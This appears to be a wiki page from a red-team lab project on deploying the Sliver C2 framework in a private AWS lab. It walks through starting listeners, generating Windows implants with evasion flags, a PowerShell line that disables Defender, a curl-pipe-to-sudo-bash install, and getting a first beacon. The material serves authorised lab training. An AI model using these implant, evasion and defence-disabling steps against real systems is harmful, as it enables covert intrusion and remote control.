<!-- markdownlint-disable -->

# 📡 Sliver

[[Home]] > Sliver

> CLI-driven, multi-platform C2 framework from BishopFox. Designed as a modern alternative to Cobalt Strike. The default redStack configuration ships with the redstack C2 profile pre-generated and an `admin` operator config ready to import.

**On this page:** Considerations · Configuration · Initial Beacon · Troubleshooting · See Also.

| At a glance |  |
|--|--|
| **Hostname** | `sliver` (private VPC only) |
| **Console** | `sliver-client` after SSH-ing into the Sliver host (Guacamole > Sliver (SSH)) |
| **Operator config** | `/home/admin/.sliver-client/configs/admin.cfg` (auto-installed at boot) |
| **URI prefix** | `/cloud/storage/objects/` (stripped before forward to Sliver) |
| **Multiplexer port** | 31337 (gRPC, internal only) |
| **Default implant** | Cross-compiled Windows `.exe` over HTTP |
| **Time to first beacon** | ~3 minutes once the lab is verified |
| **Full docs** | [Sliver wiki](https://github.com/BishopFox/sliver/wiki) |

> [!NOTE]
> Sliver runs as a daemon that exposes a gRPC multiplexer on port 31337. Operators connect via `sliver-client`, which speaks gRPC and authenticates with a per-operator `.cfg` file. Multiple operators can attach to the same daemon simultaneously and see each other's sessions, tasking, and listener output.

---

<details open>
<summary>

## • Considerations

</summary>

### - When Sliver is the right pick

- **CLI-first workflow:** If you prefer a terminal over a browser GUI, Sliver feels natural. Tab-completion, command history, scriptable. Useful for muscle memory transfer to/from real engagements.
- **Cross-platform implants:** Sliver cross-compiles to Windows / Linux / macOS from a single command. The `--os` and `--arch` flags do the work; no separate builders.
- **Multi-transport:** HTTP/S is what redStack wires up to the redirector, but Sliver also supports DNS, mTLS, and WireGuard out of the box. Useful when you want to compare beacon characteristics across transports.
- **One operator, one box, fast:** No Docker stack, no UI server, no DB to manage. Just a daemon and a client. Boots fast, restarts fast.
- **Cobalt-Strike-like idiom:** If you've used Cobalt or are migrating away from it, Sliver's `sessions`, `use`, `tasks`, `interact` mental model is familiar.

### - When to skip Sliver

- **Multi-operator coordination at scale:** Sliver supports multiplayer, but Mythic's UI for assigning callbacks to operators, reviewing tasking, and sharing files between operators is more refined. For a 5+ operator engagement, Mythic wins.
- **Visual demos / training:** A web UI with a callback table is easier to point at on a screen than a CLI. For workshops, lean Mythic or Havoc.
- **Modern evasion testing:** Sliver implants are well-known to AV vendors. The default Windows implant lights up Defender immediately. For evasion practice, Havoc demons are stronger out of the box.

### - Sizing tradeoffs

Default `t3.small` (2 vCPU, 2 GB RAM, 25 GB disk):

- More than enough for a single-operator lab. Sliver is light.
- Implant compilation hits CPU briefly during `generate` (Go cross-compile). 2 vCPU handles it cleanly.
- If you regularly cross-compile large staged implants, bump to `t3.medium`.

Disk: 25 GB. Generated implants land in `/tmp` by default. Periodic cleanup keeps disk healthy across long sessions.

### - What ships pre-installed

| Component | Where |
|-----------|-------|
| Sliver server binary | `/usr/local/bin/sliver-server` (symlink to `/root/sliver-server`) |
| Sliver client | Bundled with server install; available on PATH as `sliver-client` |
| systemd unit | `sliver.service` (auto-start enabled at boot) |
| Operator config | `/home/admin/.sliver-client/configs/admin.cfg` (loaded on first `sliver-client` invocation) |
| Pre-built C2 profile | `/home/admin/redstack-c2-profile.json` (import once, used by `generate --c2profile redstack`) |

The redstack C2 profile pre-bakes the `X-Request-ID` header value so generated implants pass the redirector's header check without manual configuration.

### - Operations model

Sliver state lives on disk in `/root/.sliver/`:

- **`/root/.sliver/configs/server.crt`, `server.key`**: TLS for the gRPC multiplexer.
- **`/root/.sliver/database/`**: BoltDB store with sessions, listeners, jobs, operators, generated implants metadata.
- **`/root/.sliver/configs/operators/`**: Operator certs (mTLS to gRPC).

A `terraform destroy && apply` cycle wipes all of this. A `systemctl restart sliver` preserves it. The `[Service] UMask=0022` override in `/etc/systemd/system/sliver.service.d/` ensures generated implants are world-readable so the `admin` user can `scp` them off the server without `sudo`.

</details>

---

<details open>
<summary>

## • Configuration

</summary>

### - What runs where

```
sliver (Debian 12) [t3.small, EBS gp3 25 GB]
├── /root/sliver-server                   The daemon binary
├── /usr/local/bin/sliver-server          Symlink for PATH
├── /etc/systemd/system/sliver.service    systemd unit
├── /etc/systemd/system/sliver.service.d/
│   └── umask.conf                        UMask=0022 override (world-readable implants)
├── /root/.sliver/                        Server state (DB, certs, jobs)
│   ├── database/                         BoltDB
│   ├── configs/                          server cert, operator certs
│   └── slivers/                          Generated implant binaries
├── /root/admin.cfg                       Pre-generated operator config (master copy)
├── /home/admin/.sliver-client/configs/
│   └── admin.cfg                         Operator config installed for the admin user
└── /home/admin/redstack-c2-profile.json  Pre-built C2 profile with redirector header baked in
```

### - sliver-server quick reference

These run as root on the Sliver host. Most ops are done from the client (`sliver-client`), but `sliver-server` has a few useful subcommands:

| Command | What it does |
|---------|-------------|
| `sliver-server operator --name X --lhost localhost --save /path/to/X.cfg --permissions all` | Generate a new operator config |
| `sliver-server unpack --force` | Re-extract the embedded armory (cross-compilation toolchains, agent templates) |
| `sliver-server version` | Print server version |

For day-to-day ops, you'll mostly use `sliver-client`.

### - sliver-client (in-console) quick reference

| Command | What it does |
|---------|-------------|
| `help` | List all commands |
| `sessions` | List active callbacks |
| `use <session-id>` | Switch to a session's interaction context |
| `interact <session-id>` | Same as `use` |
| `tasks` | List recent tasking |
| `c2profiles list` / `c2profiles import --file X --name Y` | Manage C2 profiles |
| `http --lhost 0.0.0.0 --lport 80` | Start an HTTP listener |
| `https --lhost 0.0.0.0 --lport 443 --domain X` | Start an HTTPS listener (with cert) |
| `dns --domains X` | Start a DNS listener |
| `generate --http <URL> --os windows --arch amd64 --format exe ...` | Generate an implant |
| `armory` | Browse / install community-contributed extensions |
| `jobs` | List running listeners (and other background jobs) |
| `kill -K <session-id>` | Terminate a session and its implant |

### - Generating implants

The `generate` command builds an implant binary. Example with all common flags:

```
sliver > generate \
  --http https://yourdomain.tld/cloud/storage/objects/ \
  --os windows \
  --arch amd64 \
  --format exe \
  --c2profile redstack \
  --name fileserver-impl \
  --evasion \
  --max-errors 100 \
  --reconnect 60 \
  --save /tmp/fileserver.exe
```

| Flag | What |
|------|------|
| `--http` / `--https` / `--mtls` / `--dns` / `--wg` | Transport. Repeat for fallback (`--http URL1 --http URL2`) |
| `--os` | `windows` / `linux` / `darwin` |
| `--arch` | `amd64` / `386` / `arm64` |
| `--format` | `exe` / `shellcode` / `shared` (DLL / .so) / `service` (Windows service binary) |
| `--c2profile` | Reference an imported profile by name |
| `--name` | Implant identifier (shows in `sessions`) |
| `--evasion` | Enable evasion features (anti-VM, anti-sandbox checks) |
| `--max-errors` | How many failed callbacks before the implant gives up |
| `--reconnect` | Seconds between callback attempts |
| `--save` | Output path |

### - C2 profile customization

The pre-built `redstack` profile lives at `/home/admin/redstack-c2-profile.json`. It's a JSON document defining the implant's HTTP behavior: User-Agent, headers, URI patterns, etc. To customize:

```bash
# On the Sliver host
nano /home/admin/redstack-c2-profile.json
# Then in sliver-client
sliver > c2profiles rm redstack
sliver > c2profiles import --file /home/admin/redstack-c2-profile.json --name redstack
```

Key fields you might tune:

- `implant_config.user_agent`: the User-Agent string the implant sends
- `implant_config.headers`: list of headers (the redstack `X-Request-ID` lives here)
- `implant_config.files` / `paths` / `extensions`: URI fragments used to construct legitimate-looking request paths
- `implant_config.nonce_query_args`: pool of letters used for cache-busting query strings

### - Multi-operator setup

To add another operator:

```bash
# On the Sliver host
sudo sliver-server operator --name alice --lhost <SLIVER_PRIVATE_IP> --save /root/alice.cfg --permissions all

# Copy alice.cfg to alice's machine. From there:
sliver-client import /path/to/alice.cfg
sliver-client
```

The `--lhost` flag is critical: it embeds the Sliver host IP into the config, so alice's client knows where to dial. Use the private IP if alice is connecting from inside the lab (e.g., another Linux host); use the public Guacamole IP with SSH tunnel if remote.

A pre-canned helper is at `/root/generate_operator_config.sh <name>` for quick adds.

### - Listeners (beyond HTTP)

The redStack redirector only proxies HTTP from `/cloud/storage/objects/` to Sliver. To use other Sliver transports:

- **HTTPS direct**: `https --lhost 0.0.0.0 --lport 443`. Requires a real cert; you'd terminate SSL at Sliver instead of the redirector. Out of scope for redStack default.
- **DNS**: `dns --domains lab.example.com`. Requires DNS server config; bypasses the redirector. Possible to wire up but not part of redStack default flow.
- **mTLS / WireGuard**: similar story; bypasses the redirector and needs separate ingress.

For redStack default, stick with HTTP-on-port-80 internally and let the redirector terminate SSL on 443 publicly.

### - Resetting between sessions

```bash
# Stop the daemon
sudo systemctl stop sliver

# Wipe state
sudo rm -rf /root/.sliver/database/*
sudo rm -f /root/.sliver/slivers/*

# Restart
sudo systemctl start sliver
```

This survives a `terraform destroy && apply` cycle automatically (since destroy wipes the EBS volume).

</details>

---

<details open>
<summary>

## • Initial Beacon

</summary>

The walkthrough to confirm Sliver is wired correctly. Assumes [[Verify|04-Verify]] is complete and the [[Redirector|09-Redirector]] cert step is done (open mode).

### - Step 1: Access the Sliver Host

Two paths:

| Method | How |
| ------ | --- |
| Via Guacamole | Click **Sliver (SSH)** in the Guacamole portal |
| From Windows workstation | Open MobaXterm > **redStack Lab** > **Sliver (SSH)** |

You can also SSH directly with `ssh -i rs-rsa-key.pem -J admin@<GUAC_PUBLIC_IP> admin@sliver` from your laptop.

### - Step 2: Connect to Sliver and Start the Listener

```bash
sliver-client
```

The pre-installed `admin.cfg` config is loaded automatically. You should land at the `sliver >` prompt within a couple of seconds.

**On first session per deployment**, import the redstack C2 profile (only needed once; Sliver persists it in the database):

```
sliver > c2profiles import --file /home/admin/redstack-c2-profile.json --name redstack
```

> [!TIP]
> If you see "profile with name 'redstack' already exists" you're good. The profile survives between client reconnects.

Start the HTTP listener:

```
sliver > http --lhost 0.0.0.0 --lport 80
```

You'll see `[*] Starting HTTP listener` then `[*] Successfully started job #N`.

> [!WARNING]
> SSL terminates at the redirector. Sliver receives plain HTTP on port 80 internally. From the target's perspective, callbacks are encrypted because the URL the implant uses is `https://yourdomain/...`.

> **[IMAGE PLACEHOLDER]:** Screenshot of the Sliver console after `http --lhost 0.0.0.0 --lport 80` showing the listener confirmation banner.

**Checkpoint:** Sliver HTTP listener active on port 80.

### - Step 3: Generate the Implant

```
sliver > generate \
  --http https://yourdomain.tld/cloud/storage/objects/ \
  --os windows --arch amd64 --format exe \
  --c2profile redstack \
  --save /tmp/implant.exe
```

Replace `yourdomain.tld` with your `redirector_domain` from tfvars, or the redirector public IP for closed mode (`https://<REDIR_PUBLIC_IP>/cloud/storage/objects/`).

The `/cloud/storage/objects/` URI prefix is critical: it's what the redirector matches before stripping and forwarding to Sliver on port 80. Wrong prefix = decoy page.

Wait ~20 seconds for cross-compilation. You'll see `[*] Generating new windows/amd64 implant binary` then `[*] Implant saved to /tmp/implant.exe`.

> **[GIF PLACEHOLDER]:** Terminal recording of the `generate` command from issue to completion. Shows the cross-compile progress and final save path.

**Checkpoint:** `/tmp/implant.exe` exists on the Sliver host.

### - Step 4: Transfer to Windows and Execute

From PowerShell on the Windows workstation:

```powershell
scp admin@sliver:/tmp/implant.exe C:\Users\Administrator\Desktop\implant.exe
```

Authenticate with the lab password when prompted. Hostname `sliver` resolves via the local hosts file. This doesn't interrupt your active Sliver console session.

Double-click `implant.exe` on the Windows desktop (or run from a cmd / PowerShell prompt). The implant connects out, hits the redirector, the redirector forwards to Sliver, and Sliver registers a new session.

> [!WARNING]
> Defender is disabled on the lab Windows workstation by default. If you re-enabled it (for evasion testing), it will quarantine the unobfuscated implant. Either disable Defender (`Set-MpPreference -DisableRealtimeMonitoring $true`) or generate the implant with `--evasion` and additional obfuscation.

> **[IMAGE PLACEHOLDER]:** Screenshot of the Sliver console showing `[*] Session #N` for the freshly-arrived implant, with the Windows hostname and user displayed.

**Checkpoint:** First Sliver session registered.

### - Step 5: Confirm the Full Path

```
sliver > sessions
```

You should see your new session listed. Interact with it:

```
sliver > use [SESSION_ID]
sliver (SESSION) > whoami
sliver (SESSION) > pwd
sliver (SESSION) > ifconfig
```

Expected: `windows\administrator` (or similar) for `whoami`.

In another terminal, tail the redirector access log:

```bash
ssh admin@redirector
sudo tail -f /var/log/apache2/redirector-ssl-access.log
```

Look for regular GET/POST requests to `/cloud/storage/objects/...`. If you see them, the chain is end-to-end working: implant > DNS > redirector cert + header check + URI route > VPC peering > Sliver HTTP listener > tasking response back.

> **[GIF PLACEHOLDER]:** Split-pane recording, Sliver console on the left running `whoami` and `pwd`, redirector log on the right showing matching POST entries.

**Checkpoint:** Lab is fully operational for Sliver. Move to [[Mythic|10-Mythic]] or [[Havoc|12-Havoc]] for the other C2 walkthroughs, or [[Kali|14-Kali]] for AD enum / attack tooling.

</details>

---

<details open>
<summary>

## • Troubleshooting

</summary>

### - `sliver-client` hangs on connect

Means the daemon isn't accepting gRPC connections. Check:

```bash
sudo systemctl status sliver
sudo ss -tlnp | grep 31337
```

If port 31337 isn't listening: `sudo systemctl restart sliver` and wait ~10 seconds for the daemon to come up. Then retry the client.

### - `sliver-server: command not found`

The Sliver install completed but the symlink wasn't created. Verify:

```bash
ls -la /root/sliver-server
ls -la /usr/local/bin/sliver-server
```

If the binary exists at `/root/sliver-server` but the symlink is missing:

```bash
sudo ln -sf /root/sliver-server /usr/local/bin/sliver-server
```

If `/root/sliver-server` itself is missing, the install failed. Re-run:

```bash
curl https://sliver.sh/install | sudo bash
```

### - `c2profiles import` fails with "no such file"

The profile is generated by cloud-init at `/home/admin/redstack-c2-profile.json`. If cloud-init was interrupted, it may not exist. Check:

```bash
ls -la /home/admin/redstack-c2-profile.json
```

If missing, generate it manually. The profile is just JSON; copy from the latest `sliver_setup.sh` in the repo's `terraform/setup_scripts/` and adjust the header value to match `terraform output deployment_info`.

### - Implant compiles but never calls back

In order:

1. **Listener is running:** `sliver > jobs` should list the HTTP listener on port 80.
2. **Network path is clear:** From the Sliver host: `curl -k -H "X-Request-ID: <token>" -A "Mozilla/5.0..." https://yourdomain.tld/cloud/storage/objects/test`. Should reach the Sliver listener (404 from Sliver = good). 200 with decoy HTML = redirector header check failed.
3. **Implant URL matches:** `--http` flag must include the full `/cloud/storage/objects/` prefix and use `https://` (the redirector terminates SSL).
4. **C2 profile baked the right header:** Compare the `X-Request-ID` value in `redstack-c2-profile.json` against `terraform output deployment_info`. If they don't match, re-generate the profile.
5. **Defender on Windows:** Check Event Viewer for Defender quarantine. Implant never executes if quarantined.

See [[Troubleshooting|18-Troubleshooting]] > Agent Won't Callback for the full checklist applying to all C2s.

### - "Operator config has no permissions" on connect

The `admin.cfg` was generated with `--permissions all`. If you're seeing permission errors, the config may have been overwritten by a manual `sliver-server operator --name admin` run without `--permissions`. Regenerate:

```bash
sudo sliver-server operator --name admin --lhost localhost --save /root/admin.cfg --permissions all
sudo cp /root/admin.cfg /home/admin/.sliver-client/configs/admin.cfg
sudo chown admin:admin /home/admin/.sliver-client/configs/admin.cfg
sudo chmod 600 /home/admin/.sliver-client/configs/admin.cfg
```

### - Generated implant is owned by root, can't `scp`

This is the umask issue the redStack systemd override exists to fix. If implants are 600 root:root instead of 644 root:root:

```bash
ls -la /etc/systemd/system/sliver.service.d/umask.conf
```

If the file doesn't exist, recreate it:

```bash
sudo mkdir -p /etc/systemd/system/sliver.service.d/
sudo tee /etc/systemd/system/sliver.service.d/umask.conf > /dev/null << 'EOF'
[Service]
UMask=0022
EOF
sudo systemctl daemon-reload
sudo systemctl restart sliver
```

Future-generated implants will be world-readable. Existing ones: `sudo chmod 644 /tmp/*.exe`.

### - Sliver service won't start after a reboot

```bash
sudo systemctl status sliver
sudo journalctl -u sliver -n 50
```

Most common: corrupted BoltDB (rare; happens if a hard kill mid-write):

```bash
sudo systemctl stop sliver
sudo mv /root/.sliver/database /root/.sliver/database.bad
sudo systemctl start sliver
# All sessions/listeners/operators are gone but the daemon comes up clean
```

For prod-like state preservation, see [[Cost Management|17-Cost-Management]] > Stop Between Sessions.

### - Multiplexer port 31337 reachable from outside the VPC

It shouldn't be. The Sliver SG only allows port 31337 from the Windows SG and Guacamole SG (so operators inside the lab can attach `sliver-client`). If you see it accessible from elsewhere, audit the SG rules:

```bash
aws ec2 describe-security-groups --filters "Name=tag:Hostname,Values=sliver" --query 'SecurityGroups[*].IpPermissions'
```

</details>

---

## • See Also

- [[Mythic|10-Mythic]], [[Havoc|12-Havoc]] for the other C2 walkthroughs in this lab
- [[Redirector|09-Redirector]] for the security model that gates traffic before it reaches Sliver
- [[Lab Architecture|05-Lab-Architecture]] for how Sliver sits in the topology
- [[Windows|13-Windows]] for the operator workstation that executes the generated implant
- [[Troubleshooting|18-Troubleshooting]] for broader lab issues

---

← **Previous:** [[Redirector|09-Redirector]]
